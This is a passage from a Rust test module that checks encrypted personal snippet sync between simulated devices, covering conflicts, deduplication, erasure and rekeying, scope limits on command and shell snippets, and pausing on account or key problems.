                replacement: text.into(),
                group_id: s.group_id.clone(),
                ..Default::default()
            })
            .unwrap();
    }

    fn texts(store: &SnippetStore) -> Vec<String> {
        let mut t: Vec<_> =
            store.list().unwrap().iter().map(|s| format!("{}={}", s.trigger, s.replacement)).collect();
        t.sort();
        t
    }

    struct Device {
        store: Arc<SnippetStore>,
        engine: Arc<SyncEngine>,
    }

    fn device(server: &Arc<FakeServer>) -> Device {
        let store = Arc::new(SnippetStore::open_in_memory().unwrap());
        let engine = engine_for(store.clone(), server.clone());
        Device { store, engine }
    }

    impl Device {
        async fn sync(&self) -> PersonalStatus {
            self.engine.sync_once().await.unwrap();
            self.engine.status().personal
        }
    }

    /// Edits, deletions and groups travel between two devices, conflicts settle on the later
    /// edit, and the server never holds anything readable.
    #[tokio::test]
    async fn personal_snippets_follow_the_user_encrypted() {
        let server = Arc::new(FakeServer::default());
        let (a, b) = (device(&server), device(&server));
        let addr = snip(&a.store, ":addr", "12 Sample Street");
        let group = a.store.create_group(snippet_store::NewGroup { name: "Home".into() }).unwrap();
        let mut sig = snip(&a.store, ":sig", "Kind regards");
        sig.group_id = Some(group.id.clone());
        edit(&a.store, &sig, "Best wishes");
        let gone = snip(&a.store, ":gone", "x");
        a.store.soft_delete(&gone.id).unwrap();

        // Off: a cycle sends nothing.
        assert_eq!(a.sync().await.state, PersonalState::Off);
        assert!(server.state.lock().unwrap().personal.is_empty());

        let key = a.engine.personal_create().await.unwrap();
        assert_eq!(a.sync().await.state, PersonalState::On);
        {
            let st = server.state.lock().unwrap();
            assert_eq!(st.personal.len(), 3, "the never-synced deletion isn't sent");
            let wire = serde_json::to_string(&st.personal).unwrap();
            for secret in ["addr", "Sample", "Home", "wishes", "snippet"] {
                assert!(!wire.contains(secret), "{secret} is readable");
            }
        }

        assert!(b.engine.personal_create().await.is_err(), "there is a key already");
        assert!(b.engine.personal_join(&PersonalKey::generate().display()).await.is_err());
        assert_eq!(b.store.personal_binding().unwrap(), None);
        b.engine.personal_join(&key).await.unwrap();
        b.sync().await;
        assert_eq!(texts(&b.store), [":addr=12 Sample Street", ":sig=Best wishes"]);
        assert_eq!(b.store.list_groups().unwrap()[0].name, "Home");

        // Both edit. The later edit wins on both.
        edit(&a.store, &addr, "from A");
        edit(&b.store, &addr, "from B");
        b.sync().await;
        a.sync().await;
        b.sync().await;
        assert_eq!(texts(&a.store), texts(&b.store));
        assert!(texts(&a.store).contains(&":addr=from B".to_string()));

        b.store.soft_delete(&addr.id).unwrap();
        b.sync().await;
        a.sync().await;
        assert_eq!(texts(&a.store), [":sig=Best wishes"]);

        // Settled: nothing more to send.
        let sent = server.state.lock().unwrap().personal.len();
        a.sync().await;
        b.sync().await;
        assert_eq!(server.state.lock().unwrap().personal.len(), sent);
    }

    /// Two devices filled from the same export don't end up with everything twice.
    #[tokio::test]
    async fn joining_with_the_same_snippets_makes_no_duplicates() {
        let server = Arc::new(FakeServer::default());
        let (a, b) = (device(&server), device(&server));
        for d in [&a, &b] {
            let g = d.store.create_group(snippet_store::NewGroup { name: "Work".into() }).unwrap();
            let mut s = snip(&d.store, ":same", "same");
            s.group_id = Some(g.id);
            edit(&d.store, &s, "same");
        }
        snip(&b.store, ":same", "but different");
        let key = a.engine.personal_create().await.unwrap();
        a.sync().await;
        b.engine.personal_join(&key).await.unwrap();
        b.sync().await;
        a.sync().await;
        for d in [&a, &b] {
            assert_eq!(texts(&d.store), [":same=but different", ":same=same"]);
            let groups = d.store.list_groups().unwrap();
            assert_eq!(groups.len(), 1);
            let same = d.store.list().unwrap().into_iter().find(|s| s.replacement == "same").unwrap();
            assert_eq!(same.group_id.as_ref(), Some(&groups[0].id));
        }
    }

    /// Changes made while a device had it turned off, a deletion included, still arrive.
    #[tokio::test]
    async fn turning_it_off_and_on_again_catches_up() {
        let server = Arc::new(FakeServer::default());
        let (a, b) = (device(&server), device(&server));
        let one = snip(&a.store, ":one", "1");
        let two = snip(&a.store, ":two", "2");
        let key = a.engine.personal_create().await.unwrap();
        a.sync().await;
        b.engine.personal_join(&key).await.unwrap();
        b.sync().await;

        a.engine.personal_disable(false).await.unwrap();
        assert_eq!(a.engine.personal_key().unwrap(), None);
        std::thread::sleep(std::time::Duration::from_millis(3));
        a.store.soft_delete(&one.id).unwrap();
        edit(&a.store, &two, "two");
        assert_eq!(a.sync().await.state, PersonalState::Off);
        b.sync().await;
        assert_eq!(texts(&b.store), [":one=1", ":two=2"]);

        a.engine.personal_join(&key).await.unwrap();
        a.sync().await;
        b.sync().await;
        assert_eq!(texts(&b.store), [":two=two"]);
        assert_eq!(texts(&a.store), [":two=two"]);
    }

    /// Erasing on one device stops the others without touching their snippets, and they don't
    /// upload everything again.
    #[tokio::test]
    async fn erasing_stops_every_device_and_keeps_snippets() {
        let server = Arc::new(FakeServer::default());
        let (a, b) = (device(&server), device(&server));
        snip(&a.store, ":keep", "me");
        let key = a.engine.personal_create().await.unwrap();
        a.sync().await;
        b.engine.personal_join(&key).await.unwrap();
        b.sync().await;
        a.engine.personal_disable(true).await.unwrap();
        assert_eq!(b.sync().await.state, PersonalState::Reset);
        assert!(server.state.lock().unwrap().personal.is_empty());
        // Started again with another key: still paused until that key is entered.
        let key = a.engine.personal_create().await.unwrap();
        a.sync().await;
        assert_eq!(b.sync().await.state, PersonalState::Reset);
        b.engine.personal_join(&key).await.unwrap();
        assert_eq!(b.sync().await.state, PersonalState::On);
        // The key is lost: B starts over, and A pauses in turn.
        assert_ne!(b.engine.personal_start_over().await.unwrap(), key);
        assert_eq!(b.sync().await.state, PersonalState::On);
        assert_eq!(a.sync().await.state, PersonalState::Reset);
        assert_eq!(server.state.lock().unwrap().personal.len(), 1);
        assert_eq!(texts(&b.store), [":keep=me"]);
        assert_eq!(texts(&a.store), [":keep=me"]);
    }

    /// What stays behind: commands, shell variables and oversized snippets. A snippet that is
    /// shared with a team later goes there, and its personal copy is blanked.
    #[tokio::test]
    async fn personal_sync_keeps_to_its_scope() {
        let server = Arc::new(FakeServer::default());
        let (a, b) = (device(&server), device(&server));
        a.store
            .create(snippet_store::NewSnippet {
                trigger: ":cmd".into(),
                replacement: "date".into(),
                kind: Some("command".into()),
                ..Default::default()
            })
            .unwrap();
        a.store
            .create(snippet_store::NewSnippet {
                trigger: ":sh".into(),
                replacement: "{{x}}".into(),
                variables: Some(serde_json::json!([{"name":"x","type":"shell","params":{}}])),
                ..Default::default()
            })
            .unwrap();
        snip(&a.store, ":big", &"x".repeat(20_000));
        let mut s = snip(&a.store, ":mine", "now ours");
        let key = a.engine.personal_create().await.unwrap();
        assert_eq!(a.sync().await.too_large, 1);
        b.engine.personal_join(&key).await.unwrap();
        b.sync().await;
        assert_eq!(texts(&b.store), [":mine=now ours"]);

        let g = a.store.create_group(snippet_store::NewGroup { name: "Shared".into() }).unwrap();
        s.group_id = Some(g.id.clone());
        edit(&a.store, &s, "now ours");
        std::thread::sleep(std::time::Duration::from_millis(3));
        a.store.set_group_team(&g.id, Some("sec")).unwrap();
        a.sync().await;
        b.sync().await;
        let key = PersonalKey::parse(&key).unwrap();
        {
            let st = server.state.lock().unwrap();
            let last = st.personal.iter().rev().find(|r| r.id == s.id).unwrap();
            assert!(matches!(key.open(last), Some(PersonalRecord::Moved)));
        }
        let on_b = b.store.get(&s.id).unwrap().unwrap();
        assert_eq!((on_b.team.as_deref(), on_b.replacement.as_str()), (Some("sec"), "now ours"));

        // And back again.
        std::thread::sleep(std::time::Duration::from_millis(3));
        a.store.set_group_team(&g.id, None).unwrap();
        a.sync().await;
        b.sync().await;
        assert_eq!(b.store.get(&s.id).unwrap().unwrap().team, None);
    }

    /// A signed-in stranger's account, a missing key and an unreadable record each pause or skip,
    /// and trouble with a team doesn't hold personal sync up.
    #[tokio::test]
    async fn personal_sync_pauses_rather_than_guesses() {
        let server = Arc::new(FakeServer::default());
        let a = device(&server);
        a.engine.personal_create().await.unwrap();
        snip(&a.store, ":s", "x");
        let mine = a.store.personal_binding().unwrap().unwrap();

        a.store.bind_personal(&PersonalBinding { sub: "someone else".into(), ..mine.clone() }).unwrap();
        assert_eq!(a.sync().await.state, PersonalState::OtherAccount);
        assert!(a.engine.personal_disable(true).await.is_err(), "not theirs to erase");
        a.store.bind_personal(&mine).unwrap();
        let key = a.engine.keys.load().unwrap().unwrap();
        a.engine.keys.delete();
        assert_eq!(a.sync().await.state, PersonalState::NeedsKey);
        assert!(server.state.lock().unwrap().personal.is_empty());
        a.engine.keys.save(&key).unwrap();

        server.state.lock().unwrap().personal.push(SealedRec {
            id: "junk".into(),
            updated_at: "2026-12-24T00:00:00.000Z".into(),
            version: 1,
            sealed: "AAAA".into(),
        });
        let st = a.sync().await;
        assert_eq!((st.state, st.unreadable), (PersonalState::On, 1));

        server.state.lock().unwrap().teams_down = true;
        snip(&a.store, ":t", "y");
        assert!(a.engine.sync_once().await.is_err());
        assert_eq!(server.state.lock().unwrap().personal.len(), 3);
    }
}
